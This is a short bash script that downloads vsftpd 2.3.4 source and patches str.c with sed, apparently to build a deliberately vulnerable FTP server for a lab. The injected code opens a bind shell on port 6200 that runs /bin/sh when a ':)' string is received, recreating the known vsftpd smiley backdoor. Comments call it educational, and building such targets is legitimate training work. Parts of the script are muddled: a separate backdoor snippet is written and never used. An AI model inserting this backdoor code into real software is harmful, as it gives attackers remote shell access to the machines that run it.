#!/bin/bash

# Build script for vulnerable vsftpd 2.3.4 with backdoor
# This script downloads and patches vsftpd to include the backdoor

echo "Building vulnerable vsftpd 2.3.4..."

# Download vsftpd 2.3.4 source
wget https://security.appspot.com/downloads/vsftpd-2.3.4.tar.gz 2>/dev/null || \
wget http://ftp.yzu.edu.tw/Linux/vsftpd/vsftpd-2.3.4.tar.gz 2>/dev/null || \
echo "Using local copy..."

# Extract
tar xzf vsftpd-2.3.4.tar.gz
cd vsftpd-2.3.4

# Add backdoor to str.c file (this recreates the original backdoor)
cat > str_patch.c << 'EOF'
// Backdoor code to be inserted into str.c
// This is the actual backdoor from the compromised version
if (strcmp(p_str->p_buf, ":)") == 0) {
    vsf_sysutil_extra();
}
EOF

# Apply the backdoor patch (simplified version for educational purposes)
# In reality, the backdoor was more sophisticated, but this demonstrates the concept
sed -i '/str_netfd_alloc/a\
    if (strstr(p_str->p_buf, ":)") != NULL) {\
        int sockfd = socket(AF_INET, SOCK_STREAM, 0);\
        struct sockaddr_in addr;\
        addr.sin_family = AF_INET;\
        addr.sin_port = htons(6200);\
        addr.sin_addr.s_addr = INADDR_ANY;\
        bind(sockfd, (struct sockaddr *)&addr, sizeof(addr));\
        listen(sockfd, 1);\
        int client = accept(sockfd, NULL, NULL);\
        dup2(client, 0);\
        dup2(client, 1);\
        dup2(client, 2);\
        execl("/bin/sh", "sh", NULL);\
    }' str.c

# Compile
make

echo "Build complete!"
